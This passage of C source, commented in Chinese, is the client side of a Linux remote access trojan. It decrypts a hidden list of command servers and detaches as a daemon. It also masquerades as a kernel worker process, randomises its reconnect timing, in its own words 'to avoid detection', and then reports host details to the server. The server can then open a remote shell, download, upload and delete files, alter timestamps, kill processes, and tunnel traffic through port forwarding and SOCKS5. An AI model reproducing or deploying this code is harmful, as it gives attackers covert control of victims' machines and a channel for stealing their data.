    if (conn_it == tunnel->connections.end()) return;
    
    ForwardConnection* conn = conn_it->second;
    
    // 发送数据到目标socket
    send(conn->sock, data, len, 0);
}

// 处理转发连接关闭
void handle_forward_close(uint32_t tunnel_id, uint32_t conn_id) {
    auto tunnel_it = g_forward_tunnels.find(tunnel_id);
    if (tunnel_it == g_forward_tunnels.end()) return;
    
    ForwardTunnel* tunnel = tunnel_it->second;
    auto conn_it = tunnel->connections.find(conn_id);
    if (conn_it == tunnel->connections.end()) return;
    
    ForwardConnection* conn = conn_it->second;
    close(conn->sock);
    delete conn;
    tunnel->connections.erase(conn_it);
}

// 检查并转发数据（在主循环中调用）
void check_forward_sockets() {
    for (auto& tunnel_pair : g_forward_tunnels) {
        ForwardTunnel* tunnel = tunnel_pair.second;
        
        for (auto& conn_pair : tunnel->connections) {
            ForwardConnection* conn = conn_pair.second;
            
            // 检查是否有数据可读
            fd_set rfds;
            struct timeval tv = {0, 0};
            FD_ZERO(&rfds);
            FD_SET(conn->sock, &rfds);
            
            if (select(conn->sock + 1, &rfds, NULL, NULL, &tv) > 0) {
                uint8_t buf[8192];
                int n = recv(conn->sock, buf, sizeof(buf), 0);
                
                if (n <= 0) {
                    // 连接关闭
                    PortForwardClosePacket pkt;
                    pkt.tunnel_id = conn->tunnel_id;
                    pkt.conn_id = conn->conn_id;
                    send_packet(g_sock, PKT_PORT_FWD_CLOSE, &pkt, sizeof(pkt));
                    
                    close(conn->sock);
                    delete conn;
                    tunnel->connections.erase(conn->conn_id);
                    break;
                } else {
                    // 转发数据到服务端
                    uint8_t* packet_buf = (uint8_t*)malloc(sizeof(PortForwardDataPacket) + n);
                    PortForwardDataPacket* data_pkt = (PortForwardDataPacket*)packet_buf;
                    data_pkt->tunnel_id = conn->tunnel_id;
                    data_pkt->conn_id = conn->conn_id;
                    data_pkt->data_len = n;
                    memcpy(packet_buf + sizeof(PortForwardDataPacket), buf, n);
                    
                    send_packet(g_sock, PKT_PORT_FWD_DATA, packet_buf, sizeof(PortForwardDataPacket) + n);
                    free(packet_buf);
                }
            }
        }
    }
}

// 格式化文件权限
void format_permissions(mode_t mode, char* buf) {
    buf[0] = S_ISDIR(mode) ? 'd' : '-';
    buf[1] = (mode & S_IRUSR) ? 'r' : '-';
    buf[2] = (mode & S_IWUSR) ? 'w' : '-';
    buf[3] = (mode & S_IXUSR) ? 'x' : '-';
    buf[4] = (mode & S_IRGRP) ? 'r' : '-';
    buf[5] = (mode & S_IWGRP) ? 'w' : '-';
    buf[6] = (mode & S_IXGRP) ? 'x' : '-';
    buf[7] = (mode & S_IROTH) ? 'r' : '-';
    buf[8] = (mode & S_IWOTH) ? 'w' : '-';
    buf[9] = (mode & S_IXOTH) ? 'x' : '-';
    buf[10] = '\0';
}

// 格式化文件大小
void format_size(off_t size, char* buf, size_t buf_size) {
    if (size < 1024) {
        snprintf(buf, buf_size, "%ld", (long)size);
    } else if (size < 1024 * 1024) {
        snprintf(buf, buf_size, "%.1fK", size / 1024.0);
    } else if (size < 1024 * 1024 * 1024) {
        snprintf(buf, buf_size, "%.1fM", size / (1024.0 * 1024.0));
    } else {
        snprintf(buf, buf_size, "%.1fG", size / (1024.0 * 1024.0 * 1024.0));
    }
}

// 获取文件列表（使用系统API）
void get_file_list(const char* path, char* output, size_t output_size) {
    DIR* dir = opendir(path);
    if (!dir) {
        snprintf(output, output_size, "Error: Cannot open directory: %s\n", strerror(errno));
        return;
    }
    
    char full_path[PATH_MAX];
    struct stat st;
    struct dirent* entry;
    char perm_buf[12];
    char size_buf[32];
    char time_buf[64];
    size_t pos = 0;
    
    // 添加 "total" 行（为了兼容性）
    pos += snprintf(output + pos, output_size - pos, "total\n");
    
    while ((entry = readdir(dir)) != NULL && pos < output_size - 256) {
        // 构造完整路径
        snprintf(full_path, sizeof(full_path), "%s/%s", path, entry->d_name);
        
        if (stat(full_path, &st) < 0) {
            continue; // 跳过无法stat的文件
        }
        
        // 格式化权限
        format_permissions(st.st_mode, perm_buf);
        
        // 格式化大小
        format_size(st.st_size, size_buf, sizeof(size_buf));
        
        // 格式化时间
        struct tm* tm_info = localtime(&st.st_mtime);
        strftime(time_buf, sizeof(time_buf), "%b %d %H:%M", tm_info);
        
        // 获取用户名和组名
        struct passwd* pw = getpwuid(st.st_uid);
        struct group* gr = getgrgid(st.st_gid);
        const char* owner = pw ? pw->pw_name : "?";
        const char* group = gr ? gr->gr_name : "?";
        
        // 输出格式: drwxr-xr-x 2 owner group 4.0K Dec 9 07:54 filename
        pos += snprintf(output + pos, output_size - pos,
                       "%s %ld %s %s %s %s %s\n",
                       perm_buf,
                       (long)st.st_nlink,
                       owner,
                       group,
                       size_buf,
                       time_buf,
                       entry->d_name);
    }
    
    closedir(dir);
    
    if (pos == 0 || pos >= output_size - 1) {
        snprintf(output, output_size, "Error: Buffer too small or empty directory\n");
    }
}

// 解密配置
// 解析配置并返回服务器列表数量
int decrypt_config(ServerConfig* servers, int max_servers, char* key, char* procname) {
    uint8_t decrypted[1024];
    
    // RC4解密（使用patch进来的密钥）
    rc4_crypt((uint8_t*)RC4_KEY, sizeof(RC4_KEY), 
             (uint8_t*)CONFIG_DATA, decrypted, 1024);
    
    // 解析配置: SERVER1|SERVER2|SERVER3:KEY:PROCNAME:RETRY_MIN:RETRY_MAX
    // 每个SERVER格式: IP:PORT 或 DOMAIN:PORT
    char config_copy[1024];
    strncpy(config_copy, (char*)decrypted, sizeof(config_copy) - 1);
    config_copy[1023] = '\0';
    
    // 策略：从后往前找，找到RETRY_MAX、RETRY_MIN、PROCNAME、KEY
    
    // 1. 最后一个冒号前面是RETRY_MAX
    char* last_colon = strrchr(config_copy, ':');
    if (!last_colon) return 0;
    
    *last_colon = '\0';
    g_reconnect_delay_max = atoi(last_colon + 1);
    if (g_reconnect_delay_max <= 0) g_reconnect_delay_max = 15;
    
    // 2. 倒数第二个冒号前面是RETRY_MIN
    char* second_last_colon = strrchr(config_copy, ':');
    if (!second_last_colon) return 0;
    
    *second_last_colon = '\0';
    g_reconnect_delay_min = atoi(second_last_colon + 1);
    if (g_reconnect_delay_min <= 0) g_reconnect_delay_min = 5;
    
    // 确保min <= max
    if (g_reconnect_delay_min > g_reconnect_delay_max) {
        int temp = g_reconnect_delay_min;
        g_reconnect_delay_min = g_reconnect_delay_max;
        g_reconnect_delay_max = temp;
    }
    
    // 3. 倒数第三个冒号前面是PROCNAME
    char* third_last_colon = strrchr(config_copy, ':');
    if (!third_last_colon) return 0;
    
    *third_last_colon = '\0';
    char* procname_start = third_last_colon + 1;
    strncpy(procname, procname_start, 63);
    procname[63] = '\0';
    
    // 4. 倒数第四个冒号前面是KEY
    char* fourth_last_colon = strrchr(config_copy, ':');
    if (!fourth_last_colon) return 0;
    
    *fourth_last_colon = '\0';
    char* key_start = fourth_last_colon + 1;
    strncpy(key, key_start, 63);
    key[63] = '\0';
    
    // 现在config_copy是SERVER列表部分
    char* servers_str = config_copy;
    int server_count = 0;
    
    // 解析SERVER列表（用|分隔）
    char* server_token = strtok(servers_str, "|");
    while (server_token && server_count < max_servers) {
        // 解析每个SERVER (HOST:PORT)
        char* colon = strchr(server_token, ':');
        if (colon) {
            *colon = '\0';
            strncpy(servers[server_count].host, server_token, 127);
            servers[server_count].host[127] = '\0';
            servers[server_count].port = (uint16_t)atoi(colon + 1);
            server_count++;
        }
        server_token = strtok(NULL, "|");
    }
    
    return server_count;
}

// 连接到服务器（支持域名解析）
int connect_to_server(const char* host, uint16_t port) {
    int sock = socket(AF_INET, SOCK_STREAM, 0);
    if (sock < 0) {
        return -1;
    }
    
    struct sockaddr_in addr;
    memset(&addr, 0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_port = htons(port);
    
    // 尝试直接解析为IP地址
    if (inet_pton(AF_INET, host, &addr.sin_addr) == 1) {
        // 是IP地址，直接连接
        if (connect(sock, (struct sockaddr*)&addr, sizeof(addr)) == 0) {
            return sock;
        }
    } else {
        // 不是IP，尝试域名解析
        struct hostent* he = gethostbyname(host);
        if (he && he->h_addr_list[0]) {
            memcpy(&addr.sin_addr, he->h_addr_list[0], sizeof(struct in_addr));
            if (connect(sock, (struct sockaddr*)&addr, sizeof(addr)) == 0) {
                return sock;
            }
        }
    }
    
    close(sock);
    return -1;
}

// 生成随机重连间隔（避免检测）
int get_random_reconnect_delay() {
    // 使用配置的延迟范围
    if (g_reconnect_delay_max <= g_reconnect_delay_min) {
        return g_reconnect_delay_min;
    }
    int range = g_reconnect_delay_max - g_reconnect_delay_min + 1;
    return g_reconnect_delay_min + (rand() % range);
}

// 守护进程化
void daemonize() {
    pid_t pid = fork();
    if (pid < 0) {
        exit(1);
    }
    if (pid > 0) {
        exit(0); // 父进程退出
    }
    
    // 子进程继续
    if (setsid() < 0) {
        exit(1);
    }
    
    // 再次fork
    pid = fork();
    if (pid < 0) {
        exit(1);
    }
    if (pid > 0) {
        exit(0);
    }
    
    // 改变工作目录到root
    chdir("/");
    
    // 关闭标准输入输出错误
    close(STDIN_FILENO);
    close(STDOUT_FILENO);
    close(STDERR_FILENO);
    
    // 重定向到/dev/null
    int fd = open("/dev/null", O_RDWR);
    if (fd >= 0) {
        dup2(fd, STDIN_FILENO);
        dup2(fd, STDOUT_FILENO);
        dup2(fd, STDERR_FILENO);
        if (fd > STDERR_FILENO) {
            close(fd);
        }
    }
}

// 正确的进程名欺骗（修改argv[0]）
void set_process_name(int argc, char* argv[], char* envp[], const char* new_name) {
    if (argc < 1 || !argv || !envp || !new_name) return;
    
    // 1. 计算argv和envp占用的总空间
    char* argv_start = argv[0];
    
    // 找到envp的末尾
    char* envp_end = NULL;
    for (int i = 0; envp[i] != NULL; i++) {
        envp_end = envp[i] + strlen(envp[i]) + 1;
    }
    
    // 2. 计算可用空间
    size_t available_space = envp_end - argv_start;
    size_t new_name_len = strlen(new_name);
    
    if (new_name_len >= available_space) {
        new_name_len = available_space - 1;
    }
    
    // 3. 备份并重新分配environ
    extern char** environ;
    int envc = 0;
    while (envp[envc] != NULL) envc++;
    
    char** new_environ = (char**)malloc((envc + 1) * sizeof(char*));
    if (new_environ) {
        for (int i = 0; i < envc; i++) {
            new_environ[i] = strdup(envp[i]);
        }
        new_environ[envc] = NULL;
        environ = new_environ;
    }
    
    // 4. 清空原argv和envp占用的内存
    memset(argv_start, 0, available_space);
    
    // 5. 拷贝新进程名到argv[0]
    strncpy(argv[0], new_name, new_name_len);
    argv[0][new_name_len] = '\0';
    
    // 6. 设置argv[1]为NULL
    if (argc > 1) {
        argv[1] = NULL;
    }
    
    // 7. 同时使用prctl设置线程名（用于/proc/pid/status）
    prctl(PR_SET_NAME, new_name, 0, 0, 0);
}

int main(int argc, char* argv[], char* envp[]) {
    ServerConfig servers[16];  // 最多支持16个服务器
    char key[64] = {0};
    char procname[64] = {0};
    
    // 从配置区域解密并解析服务器列表
    int server_count = decrypt_config(servers, 16, key, procname);
    
    if (server_count == 0) {
        // 配置无效
        return 1;
    }
    
    // 设置进程名（正确的方法：修改argv[0]）
    if (strlen(procname) > 0) {
        set_process_name(argc, argv, envp, procname);
    }
    
    // 守护进程化（后台运行）
    daemonize();
    
    // 初始化随机数生成器
    srand(time(NULL) ^ getpid());
    
    // 设置全局通讯密钥
    strncpy(g_comm_key, key, sizeof(g_comm_key) - 1);
    
    signal(SIGINT, signal_handler);
    signal(SIGTERM, signal_handler);
    signal(SIGPIPE, SIG_IGN);
    signal(SIGCHLD, SIG_IGN);
    
    char hostname[128] = {0};
    gethostname(hostname, sizeof(hostname) - 1);
    
    struct passwd* pw = getpwuid(getuid());
    const char* username = pw ? pw->pw_name : "unknown";

    int current_server = 0;  // 当前尝试的服务器索引
    int retry_count = 0;     // 当前服务器的重试次数
    
    while (g_running) {
        // 尝试连接当前服务器
        ServerConfig* server = &servers[current_server];
        g_sock = connect_to_server(server->host, server->port);
        
        if (g_sock < 0) {
            // 连接失败，尝试下一个服务器
            retry_count++;
            
            // 如果当前服务器尝试了3次，切换到下一个
            if (retry_count >= 3) {
                current_server = (current_server + 1) % server_count;
                retry_count = 0;
            }
            
            // 随机延迟后重试
            int delay = get_random_reconnect_delay();
            sleep(delay);
            continue;
        }
        
        // 连接成功，重置重试计数
        retry_count = 0;
        
        
        // 发送客户端信息
        ClientInfoPacket info;
        memset(&info, 0, sizeof(info));
        strncpy(info.hostname, hostname, sizeof(info.hostname) - 1);
        strncpy(info.username, username, sizeof(info.username) - 1);
        
        struct utsname un;
        if (uname(&un) == 0) {
            snprintf(info.os_info, sizeof(info.os_info), "%s %s %s", 
                    un.sysname, un.release, un.machine);
        } else {
            strcpy(info.os_info, "Linux");
        }
        info.pid = getpid();
        
        send_packet(g_sock, PKT_CLIENT_INFO, &info, sizeof(info));
        
        // 主循环
        time_t last_hb = time(NULL);
        char buf[131072]; // 128KB缓冲区（足够接收分块数据）
        
        while (g_running) {
            // 心跳
            time_t now = time(NULL);
            if (now - last_hb >= 30) {
                if (send_packet(g_sock, PKT_HEARTBEAT, NULL, 0) < 0) break;
                last_hb = now;
            }
            
            // 准备select
            fd_set rfds;
            FD_ZERO(&rfds);
            FD_SET(g_sock, &rfds);
            int maxfd = g_sock;
            
            if (g_shell_master >= 0) {
                FD_SET(g_shell_master, &rfds);
                if (g_shell_master > maxfd) maxfd = g_shell_master;
            }
            
            struct timeval tv = {0, 100000};
            int ret = select(maxfd + 1, &rfds, NULL, NULL, &tv);
            
            if (ret < 0) break;
            
            // 读取shell输出
            if (g_shell_master >= 0 && FD_ISSET(g_shell_master, &rfds)) {
                int n = read(g_shell_master, buf, sizeof(buf) - 1);
                if (n > 0) {
                    send_packet(g_sock, PKT_SHELL_OUTPUT, buf, n);
                } else if (n < 0 && errno != EAGAIN && errno != EWOULDBLOCK) {
                    stop_shell();
                }
            }
            
            // 检查端口转发的socket
            check_forward_sockets();
            
            // 检查SOCKS5代理的socket
            check_socks5_sockets();
            
            // 接收服务器消息
            if (FD_ISSET(g_sock, &rfds)) {
                PacketHeader hdr;
                ret = recv_packet(g_sock, &hdr, buf, sizeof(buf) - 1, 0);
                if (ret < 0) break;
                if (ret == 0) continue;
                
                switch (hdr.type) {
                    case PKT_HEARTBEAT:
                        break;
                        
                    case PKT_SHELL_START: {
                        stop_shell();
                        
                        // 解析ShellStartPacket
                        int use_memfd = 0;
                        const char* shell_path = "/bin/bash";
                        const char* fake_name = "[kworker/0:0]";
                        
                        if (hdr.length >= sizeof(ShellStartPacket)) {
                            ShellStartPacket* pkt = (ShellStartPacket*)buf;
                            use_memfd = pkt->use_memfd;
                            if (pkt->shell_path[0] != '\0') {
                                shell_path = pkt->shell_path;
                            }
                            if (pkt->fake_name[0] != '\0') {
                                fake_name = pkt->fake_name;
                            }
                        } else if (hdr.length > 0) {
                            // 兼容旧格式（直接传shell路径字符串）
                            shell_path = buf;
                        }
                        
                        start_shell(shell_path, use_memfd, fake_name);
                        break;
                    }
                        
                    case PKT_SHELL_STOP:
                        stop_shell();
                        break;
                        
                    case PKT_SHELL_INPUT:
                        if (g_shell_master >= 0 && hdr.length > 0) {
                            write(g_shell_master, buf, hdr.length);
                        }
                        break;
                        
                    case PKT_FILE_LIST_REQ: {
                        const char* dir_path = hdr.length > 0 ? buf : "/";
                        char result[8192];
                        get_file_list(dir_path, result, sizeof(result));
                        send_packet(g_sock, PKT_FILE_LIST_RESP, result, strlen(result));
                        break;
                    }
                    
                    case PKT_FILE_DOWNLOAD_REQ: {
                        if (hdr.length > 0) {
                            buf[hdr.length] = '\0';
                            FILE* fp = fopen(buf, "rb");
                            if (fp) {
                                fseek(fp, 0, SEEK_END);
                                long fsize = ftell(fp);
                                fseek(fp, 0, SEEK_SET);
                                
                                // 限制单个文件最大100MB
                                if (fsize > 0 && fsize < 100*1024*1024) {
                                    // 使用分块传输
                                    uint32_t total_chunks = (fsize + CHUNK_SIZE - 1) / CHUNK_SIZE;
                                    char* chunk_buf = (char*)malloc(CHUNK_SIZE);
                                    
                                    if (chunk_buf) {
                                        for (uint32_t i = 0; i < total_chunks; i++) {
                                            size_t to_read = (i == total_chunks - 1) ? 
                                                           (fsize - i * CHUNK_SIZE) : CHUNK_SIZE;
                                            size_t nread = fread(chunk_buf, 1, to_read, fp);
                                            
                                            if (nread > 0) {
                                                // 构造分块包
                                                FileChunkHeader chunk_hdr;
                                                chunk_hdr.chunk_id = i;
                                                chunk_hdr.total_chunks = total_chunks;
                                                chunk_hdr.chunk_size = nread;
                                                chunk_hdr.file_size = fsize;
                                                chunk_hdr.is_upload = 0; // 下载
                                                
                                                // 发送: chunk_header + chunk_data
                                                char* packet = (char*)malloc(sizeof(chunk_hdr) + nread);
                                                memcpy(packet, &chunk_hdr, sizeof(chunk_hdr));
                                                memcpy(packet + sizeof(chunk_hdr), chunk_buf, nread);
                                                
                                                send_packet(g_sock, PKT_FILE_CHUNK, packet, 
                                                          sizeof(chunk_hdr) + nread);
                                                
                                                free(packet);
                                                
                                                // 延迟避免发送太快
                                                usleep(50000); // 50ms
                                            } else {
                                                break;
                                            }
                                        }
                                        free(chunk_buf);
                                    }
                                } else {
                                    send_packet(g_sock, PKT_FILE_CHUNK, (uint8_t*)"ERROR:SIZE", 10);
                                }
                                fclose(fp);
                            } else {
                                send_packet(g_sock, PKT_FILE_CHUNK, (uint8_t*)"ERROR:OPEN", 10);
                            }
                        }
                        break;
                    }
                    
                    case PKT_FILE_DELETE_REQ: {
                        if (hdr.length > 0) {
                            buf[hdr.length] = '\0';
                            int result = remove(buf);
                            const char* msg = (result == 0) ? "OK" : "ERROR";
                            send_packet(g_sock, PKT_FILE_DELETE_RSP, (uint8_t*)msg, strlen(msg));
                        }
                        break;
                    }
                    
                    case PKT_FILE_CHMOD_REQ: {
                        if (hdr.length >= sizeof(FileChmodPacket)) {
                            FileChmodPacket* chmod_req = (FileChmodPacket*)buf;
                            FileChmodRespPacket resp;
                            memset(&resp, 0, sizeof(resp));
                            
                            if (chmod(chmod_req->path, chmod_req->mode) == 0) {
                                resp.success = 1;
                                snprintf(resp.message, sizeof(resp.message), 
                                        "Changed permissions of %s to %o", chmod_req->path, chmod_req->mode);
                            } else {
                                resp.success = 0;
                                snprintf(resp.message, sizeof(resp.message), 
                                        "Failed to chmod %s: %s", chmod_req->path, strerror(errno));
                            }
                            
                            send_packet(g_sock, PKT_FILE_CHMOD_RSP, &resp, sizeof(resp));
                        }
                        break;
                    }
                    
                    case PKT_FILE_TOUCH_REQ: {
                        if (hdr.length >= sizeof(FileTouchPacket)) {
                            FileTouchPacket* touch_req = (FileTouchPacket*)buf;
                            FileTouchRespPacket resp;
                            memset(&resp, 0, sizeof(resp));
                            
                            struct timespec times[2];
                            times[0].tv_sec = touch_req->atime;
                            times[0].tv_nsec = 0;
                            times[1].tv_sec = touch_req->mtime;
                            times[1].tv_nsec = 0;
                            
                            if (utimensat(AT_FDCWD, touch_req->path, times, 0) == 0) {
                                resp.success = 1;
                                snprintf(resp.message, sizeof(resp.message), 
                                        "Updated timestamps of %s", touch_req->path);
                            } else {
                                resp.success = 0;
                                snprintf(resp.message, sizeof(resp.message), 
                                        "Failed to touch %s: %s", touch_req->path, strerror(errno));
                            }
                            
                            send_packet(g_sock, PKT_FILE_TOUCH_RSP, &resp, sizeof(resp));
                        }
                        break;
                    }
                    
                    case PKT_SYSINFO_REQ: {
                        // 系统信息请求
                        SysInfoPacket sysinfo;
                        memset(&sysinfo, 0, sizeof(sysinfo));
                        collect_system_info(&sysinfo);
                        send_packet(g_sock, PKT_SYSINFO_RESP, &sysinfo, sizeof(sysinfo));
                        break;
                    }
                    
                    case PKT_PROCESS_LIST_REQ: {
                        // 进程列表请求
                        send_process_list(g_sock);
                        break;
                    }
                    
                    case PKT_PROCESS_KILL: {
                        // 结束进程请求
                        if (hdr.length >= sizeof(ProcessKillPacket)) {
                            ProcessKillPacket* kill_req = (ProcessKillPacket*)buf;
                            ProcessKillRespPacket resp;
                            memset(&resp, 0, sizeof(resp));
                            resp.pid = kill_req->pid;
                            
                            int sig = kill_req->signal > 0 ? kill_req->signal : SIGKILL;
                            if (kill(kill_req->pid, sig) == 0) {
                                resp.success = 1;
                                snprintf(resp.message, sizeof(resp.message), "Process %u killed successfully", kill_req->pid);
                            } else {
                                resp.success = 0;
                                snprintf(resp.message, sizeof(resp.message), "Failed to kill process %u: %s", kill_req->pid, strerror(errno));
                            }
                            
                            send_packet(g_sock, PKT_PROCESS_KILL_RESP, &resp, sizeof(resp));
                        }
                        break;
                    }
                    
                    case PKT_NETSTAT_REQ: {
                        // 网络连接请求
                        send_netstat_list(g_sock);
                        break;
                    }
                    
                    case PKT_CLIENT_EXIT: {
                        // 收到退出命令，清理并退出
                        g_running = 0;
                        break;
                    }
                    
                    case PKT_PORT_FWD_START: {
                        if (hdr.length >= sizeof(PortForwardStartPacket)) {
                            PortForwardStartPacket* pkt = (PortForwardStartPacket*)buf;
                            start_port_forward(pkt);
                        }
                        break;
                    }
                    
                    case PKT_PORT_FWD_STOP: {
                        if (hdr.length >= sizeof(uint32_t)) {
                            uint32_t tunnel_id = *(uint32_t*)buf;
                            stop_port_forward(tunnel_id);
                        }
                        break;
                    }
                    
                    case PKT_PORT_FWD_CONNECT: {
                        if (hdr.length >= sizeof(PortForwardConnectPacket)) {
                            PortForwardConnectPacket* pkt = (PortForwardConnectPacket*)buf;
                            handle_forward_connect(pkt->tunnel_id, pkt->conn_id);
                        }
                        break;
                    }
                    
                    case PKT_PORT_FWD_DATA: {
                        if (hdr.length >= sizeof(PortForwardDataPacket)) {
                            PortForwardDataPacket* pkt = (PortForwardDataPacket*)buf;
                            uint8_t* data = (uint8_t*)(buf + sizeof(PortForwardDataPacket));
                            handle_forward_data(pkt->tunnel_id, pkt->conn_id, data, pkt->data_len);
                        }
                        break;
                    }
                    
                    case PKT_PORT_FWD_CLOSE: {
                        if (hdr.length >= sizeof(PortForwardClosePacket)) {
                            PortForwardClosePacket* pkt = (PortForwardClosePacket*)buf;
                            handle_forward_close(pkt->tunnel_id, pkt->conn_id);
                        }
                        break;
                    }
                    
                    case PKT_SOCKS5_START: {
                        if (hdr.length >= sizeof(Socks5StartPacket)) {
                            Socks5StartPacket* pkt = (Socks5StartPacket*)buf;
                            handle_socks5_start(pkt->proxy_id);
                        }
                        break;
                    }
                    
                    case PKT_SOCKS5_STOP: {
                        if (hdr.length >= sizeof(uint32_t)) {
                            uint32_t proxy_id = *(uint32_t*)buf;
                            handle_socks5_stop(proxy_id);
                        }
                        break;
                    }
                    
                    case PKT_SOCKS5_CONNECT: {
                        if (hdr.length >= sizeof(Socks5ConnectPacket)) {
                            Socks5ConnectPacket* pkt = (Socks5ConnectPacket*)buf;
                            handle_socks5_connect(pkt);
                        }
                        break;
                    }
                    
                    case PKT_SOCKS5_DATA: {
                        if (hdr.length >= sizeof(Socks5DataPacket)) {
                            Socks5DataPacket* pkt = (Socks5DataPacket*)buf;
                            uint8_t* data = (uint8_t*)(buf + sizeof(Socks5DataPacket));
                            handle_socks5_data(pkt->proxy_id, pkt->conn_id, data, pkt->data_len);
                        }
                        break;
                    }
                    
                    case PKT_SOCKS5_CLOSE: {
                        if (hdr.length >= sizeof(Socks5ClosePacket)) {
                            Socks5ClosePacket* pkt = (Socks5ClosePacket*)buf;
                            handle_socks5_close(pkt->proxy_id, pkt->conn_id);
                        }
                        break;
                    }
                    
                    case PKT_FILE_CHUNK: {
                        // 接收文件块（用于上传）
                        static FILE* upload_fp = NULL;
                        static char upload_path[512] = {0};
                        static uint32_t expected_chunk = 0;
                        static uint32_t total_chunks_expected = 0;
                        
                        if (hdr.length < sizeof(FileChunkHeader)) {
                            // 可能是错误消息或路径
                            if (hdr.length > 0 && hdr.length < 512) {
                                memcpy(upload_path, buf, hdr.length);
                                upload_path[hdr.length] = '\0';
                                
                                // 准备接收文件
                                if (upload_fp) {
                                    fclose(upload_fp);
                                }
                                upload_fp = fopen(upload_path, "wb");
                                expected_chunk = 0;
                                total_chunks_expected = 0;
                                
                                if (!upload_fp) {
                                    send_packet(g_sock, PKT_FILE_UPLOAD_RSP, (uint8_t*)"ERROR", 5);
                                }
                            }
                        } else {
                            FileChunkHeader* chunk_hdr = (FileChunkHeader*)buf;
                            
                            if (chunk_hdr->chunk_id == 0) {
                                total_chunks_expected = chunk_hdr->total_chunks;
                            }
                            
                            if (upload_fp && chunk_hdr->chunk_id == expected_chunk) {
                                uint8_t* data = (uint8_t*)(buf + sizeof(FileChunkHeader));
                                fwrite(data, 1, chunk_hdr->chunk_size, upload_fp);
                                expected_chunk++;
                                
                                // 所有块接收完成
                                if (expected_chunk >= total_chunks_expected) {
                                    fclose(upload_fp);
                                    upload_fp = NULL;
                                    send_packet(g_sock, PKT_FILE_UPLOAD_RSP, (uint8_t*)"OK", 2);
                                    expected_chunk = 0;
                                    total_chunks_expected = 0;
                                }
                            }
                        }
                        break;
                    }
                }
            }
        }
        
        stop_shell();
        close(g_sock);
        g_sock = -1;
        
        if (g_running) {
            sleep(5);
        }
    }
    
    return 0;
}
